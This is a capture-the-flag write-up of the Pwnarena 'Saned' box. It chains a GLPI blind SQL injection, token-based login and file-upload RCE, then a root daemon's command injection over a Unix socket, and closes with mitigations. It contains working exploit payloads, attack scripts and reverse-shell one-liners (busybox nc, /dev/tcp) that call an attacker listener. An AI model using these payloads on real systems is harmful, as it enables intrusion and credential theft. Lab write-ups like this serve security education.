---
title: "Pwnarena: Saned Box Write-up"
published: 2026-12-13
tags: [Write-ups, CTF, Pwnarena, web-security, write-up, linux]
coverImage:
  src: './saned.jpeg'
  alt: "Pwnarena: Saned Box Write-up"
toc: true
---

# Saned — Chaining Two GLPI CVEs to Root

A technical walkthrough of a multi-stage exploitation chain involving two GLPI vulnerabilities: an unauthenticated SQL injection and an authenticated remote code execution vulnerability, followed by a privilege escalation through a misconfigured privileged daemon.

## Overview

The Saned challenge demonstrates how multiple security weaknesses can be chained together to achieve complete system compromise.

The target was running **GLPI 10.0.17**, an IT asset management platform affected by two vulnerabilities:

- **CVE-2025-24799** — Unauthenticated SQL Injection through the inventory endpoint.
- **CVE-2025-24801** — Authenticated Remote Code Execution through malicious PHP file upload and execution.

By chaining these vulnerabilities, it was possible to move from an unauthenticated position to administrative access, execute commands as `www-data`, and eventually obtain root privileges.

The final privilege escalation was possible because of an additional command injection vulnerability in a custom daemon running with elevated privileges.

## 1. Reconnaissance

The first step was identifying the application and determining its exact version.

Initial inspection of the web application and exposed files revealed:

- Application: GLPI
- Version: 10.0.17 (confirmed directly from `/CHANGELOG.md`)
- Web server: Apache 2.4.58
- Operating system: Ubuntu

Checking `/CHANGELOG.md` gave a quick, reliable way to verify the exact release:

```bash
curl -s http://10.64.0.10/CHANGELOG.md | head -n 15
```

```text
# GLPI changes

The present file will list all changes made to the project; according to the
[Keep a Changelog](http://keepachangelog.com/) project.

## [10.0.17] 2024-11-06

### Added
```

The identified version was particularly interesting because GLPI 10.0.17 falls within the affected version range of both **CVE-2025-24799** and **CVE-2025-24801**.

Instead of immediately attempting authentication or password cracking, I focused on identifying vulnerabilities that could provide an initial entry point.

## 2. Initial Access — CVE-2025-24799

### Time-Based Blind SQL Injection

GLPI's inventory AJAX endpoint (`/index.php/ajax/`) processes XML payloads where `<deviceid>` is interpolated directly into an `INSERT` statement. Standard `' OR ...` payloads break the syntax because the query expects multiple columns.

Closing `<deviceid>` with `'`, injecting a conditional `SLEEP`, padding the remaining columns with `0`, and commenting out the rest with `#` triggers a time delay:

```bash
curl -s -X POST "http://10.64.0.10/index.php/ajax/" \
  -H "Content-Type: application/xml" \
  --data-binary '<xml><QUERY>get_params</QUERY><deviceid>'\'', IF((1=1),(SELECT SLEEP(3)),1), 0, 0, 0, 0, 0, 0);#</deviceid><content>test</content></xml>'
```

A consistent ~3-second response delay confirmed unauthenticated blind SQL injection.

### Extracting the Admin `api_token`

Using binary search over ASCII values with double-delay checks and a 70% delay threshold to filter out jitter, I queried `glpi_users` via blind SQL injection on `/index.php/ajax/`:

- **Username:** `glpi`
- **Password hash (`bcrypt`):** Skipped (~33 hours for `rockyou.txt` at ~116 H/s on CPU)
- **API Token (`api_token`):** `c439b8ec532a176be14283cacee4567b02a9bbc4`

### Authenticating as `glpi`

Direct REST API authentication returned `ERROR_NOT_ALLOWED_IP` due to IP restrictions:

```bash
curl -s -X GET "http://10.64.0.10/apirest.php/initSession" \
  -H "Authorization: user_token c439b8ec532a176be14283cacee4567b02a9bbc4"
```

```json
["ERROR_NOT_ALLOWED_IP","There isn't an active API client matching your IP address..."]
```

Instead, `/front/login.php` accepted `user_token` when paired with `_glpi_csrf_token` and the dynamic `field*` inputs:

```python
import requests, re, bs4
requests.packages.urllib3.disable_warnings()

BASE = "http://10.64.0.10"
TOKEN = "c439b8ec532a176be14283cacee4567b02a9bbc4"

s = requests.Session()
s.verify = False
s.headers.update({"User-Agent": "Mozilla/5.0"})

# Step 1 — GET login page (cookie + CSRF + fields)
r = s.get(f"{BASE}/front/login.php")
soup = bs4.BeautifulSoup(r.text, "html.parser")
csrf = (soup.find("meta", {"name": "glpi:csrf_token"}) or
        soup.find("meta", {"property": "glpi:csrf_token"}))["content"]
fields = re.findall(r'name="(field[a-z0-9]{6,})"', r.text)
print(f"CSRF: {csrf[:16]}...  Fields: {fields}")

# Step 2 — POST with user_token + ALL fields + redirect
data = {
    "redirect": "",
    "_glpi_csrf_token": csrf,
    "auth": "local",
    "submit": "",
    "user_token": TOKEN,
}
for f in fields:
    data[f] = "x"

r2 = s.post(f"{BASE}/front/login.php", data=data, allow_redirects=False)
print(f"POST: {r2.status_code} -> {r2.headers.get('Location', '(no redirect)')}")

# Step 3 — Verify session
r3 = s.get(f"{BASE}/front/central.php", allow_redirects=False)
if r3.status_code == 200:
    print(f"[+] Session valid: {dict(s.cookies)}")
else:
    print(f"[-] Session invalid ({r3.status_code})")
```

```bash
└─$ python x.py  
CSRF: 2e5b689d8064e3f6...  Fields: ['fielda6b1f16523418c', 'fieldb6b1f16523418e', 'fieldc6b1f16523418f']
POST: 302 -> /front/central.php
[+] Session valid: {'glpi_c1df5875870745c356a13bc83d0ddff9': 'mkr4st3n9plnm0nkerlcme9hdd', 'glpi_c1df5875870745c356a13bc83d0ddff9_rememberme': '%5B2%2C%22zGD1g8gv7cYuFP1ERC4JPIkJMQYrM3ZTuFLRKUbG%22%5D'}
```

A `302` redirect to `/front/central.php` with a `glpi_*` cookie confirmed an authenticated `glpi` session.

## 3. Chaining the CVEs

The two stages are combined into a single PoC available at **[github.com/Ryuk0x01/GLPI-10.0.17-To-RCE](https://github.com/Ryuk0x01/GLPI-10.0.17-To-RCE)**. It takes the target URL and runs the entire chain — SQLi extraction, `user_token` login, and the `pdffont` RCE — in one command:

```bash
python3 exploit.py --url http://10.64.0.10/
```

```text
[*] Stage 1 — CVE-2025-24799 (unauthenticated SQLi)
  [+] injection works
  [+] glpi_users exists
  [*] extracting api_token (binary search, ~90s)...
  [>] token: c439b8ec532a176be14283cacee4567b02a9bbc4
  [+] api_token = c439b8ec532a176be14283cacee4567b02a9bbc4
[*] Stage 2 — authenticate via /front/login.php (user_token)
  [+] admin session: glpi_c1df5875870745c356a13bc83d0ddff9
[*] Stage 3 — CVE-2025-24801 (pdffont LFI → RCE)
  [!] update didn't persist (ext=?), creating new type
  [+] created new Document Type with php
  [+] uploaded pwn9979c95a.php
  [+] pdffont = /var/www/html/files/_tmp/pwn9979c95a

[✓] id
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(saned)
```

A shell as `www-data`, member of the `saned` group — the pivot for the privilege escalation stage.


### Reverse shell as `www-data`

With the token already extracted, Stage 1 can be skipped. A listener on Kali plus the combined PoC with a reverse-shell command yields an interactive `www-data` session.

Terminal 1 — trigger:

```bash
python3 exploit.py --url http://10.64.0.10/ \
  --token c439b8ec532a176be14283cacee4567b02a9bbc4 \
  --cmd "busybox nc $IP 4444 -e bash"
```

```text
[*] Skipping SQLi — using provided token
  [+] api_token = c439b8ec532a176be14283cacee4567b02a9bbc4
[*] Stage 2 — authenticate via /front/login.php (user_token)
  [+] admin session: glpi_c1df5875870745c356a13bc83d0ddff9
[*] Stage 3 — CVE-2025-24801 (pdffont LFI → RCE)
  [+] Document Type 1 ext = jpg,jpeg,php (verified)
  [+] uploaded pwn6fa76d89.php
  [+] pdffont = /var/www/html/files/_tmp/pwn6fa76d89
```

Terminal 2 — listener:

```bash
└─$ nc -lnvp 4444   
listening on [any] 4444 ...
connect to [$IP] from (UNKNOWN) [10.64.0.10] 35866
id
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(saned)
python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@saned:/var/www/html/front$ 
```

The shell uses `busybox nc -e` because the target ships `busybox`, whose `nc` supports `-e`. On targets without busybox, the equivalent is `bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'`.

The interactive shell survives `_tmp` cleanup — the shell process is already running in memory, independent of the file that spawned it.

### User flag

The webroot itself is readable by `www-data`, and the user flag sits directly in it:

```bash
www-data@saned:/var/www$ cat user.txt
pwn{...}
```

## 4. Privilege Escalation — `saned-dispatchd` Command Injection

The `id` output from the `www-data` shell shows membership in a non-default group:

```bash
www-data@saned:/var/www$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(saned)
```

`saned` (GID 1001) corresponds to `/opt/saned/`, which holds the inventory dispatch daemon:

```bash
www-data@saned:/var/www$ ls -la /opt/saned/
-rwxr-xr-x 1 root root 2875 Dec  5 23:13 saned-dispatchd.py
drwxr-xr-x 2 root root 4096 Dec  5 23:13 playbooks
```

The daemon's socket lives at `/run/saned/`:

```bash
www-data@saned:/var/www$ ls -la /run/saned/
srw-rw---- 1 root saned 0 dispatch.sock
```

Mode `0660`, owner `root:saned` — `www-data` can write to it because it belongs to the `saned` group.

### The vulnerability

Reading the daemon's source reveals the injection in `run_job()`:

```python
assigns = "".join("export {}={};".format(k, v) for k, v in env.items())
cmd = "{} {} {}".format(assigns, script, target)
proc = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
```

- `target` is validated with `TARGET_RE = ^[A-Za-z0-9._-]+$` — no injection there
- the `env` dict is interpolated **raw** into a shell string — injectable
- `shell=True` passes everything to `/bin/sh -c`

A value like `"1; id; #"` becomes:

```bash
export X=1; id; #; /opt/saned/playbooks/healthcheck.sh localhost
```

`id` runs as a separate command; `#` comments out the playbook call.

### Exploiting the socket

The daemon expects one JSON job per line. A minimal client, written to `/tmp/dispatch.py` on the target:

```python
import socket, json, sys

SOCK = "/run/saned/dispatch.sock"
cmd = sys.argv[1] if len(sys.argv) > 1 else "id"

job = {
    "playbook": "healthcheck",
    "target":   "localhost",
    "env":      {"X": f"1; {cmd}; #"},
}

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)
s.sendall((json.dumps(job) + "\n").encode())

resp = b""
while True:
    c = s.recv(8192)
    if not c:
        break
    resp += c
s.close()
print(resp.decode())
```

Testing with `id`:

```bash
www-data@saned:/var/www$ python3 /tmp/dispatch.py "id"
```

```json
{"ok": true, "rc": 0, "out": "uid=0(root) gid=0(root) groups=0(root)\n", "err": ""}
```

The injected command runs with the daemon's UID — root.

### Root flag

```bash
www-data@saned:/var/www$ python3 /tmp/dispatch.py "cat /root/root.txt"
```

```json
{"ok": true, "rc": 0, "out": "pwn{...}\n", "err": ""}
```


## 5. Complete Chain

```
┌──────────────────────────────────────────────────────────────┐
│ 1. CVE-2025-24799  POST /index.php/ajax/                     │
│    Time-based blind SQLi → api_token                         │
└──────────────────────────┬───────────────────────────────────┘
                           ▼
┌──────────────────────────────────────────────────────────────┐
│ 2. POST /front/login.php                                     │
│    user_token (api_token) → admin session cookie             │
└──────────────────────────┬───────────────────────────────────┘
                           ▼
┌──────────────────────────────────────────────────────────────┐
│ 3. CVE-2025-24801  pdffont LFI in TCPDF                      │
│    enable php → upload shell → set pdffont → trigger         │
│    → RCE as www-data                                         │
└──────────────────────────┬───────────────────────────────────┘
                           ▼
┌──────────────────────────────────────────────────────────────┐
│ 4. /run/saned/dispatch.sock (root:saned 0660)                │
│    env dict command injection → RCE as root                  │
└──────────────────────────────────────────────────────────────┘

```

## 6. Mitigation

Both GLPI vulnerabilities were fixed in **10.0.18**. The custom daemon is independent and needs its own fix.

| Layer | Fix |
|---|---|
| CVE-2025-24799 | Upgrade to 10.0.18+; restrict `/index.php/ajax/` to trusted inventory agents |
| CVE-2025-24801 | Upgrade to 10.0.18+; block `.php`/`.phtml`/`.phar` in document types; sanitize `pdffont` |
| `saned-dispatchd` | `subprocess.run([script, target], env={**os.environ, **env}, shell=False)` |
| Socket permissions | Restrict `saned` group membership; run the daemon as a low-privileged user via `User=saned` in the systemd unit |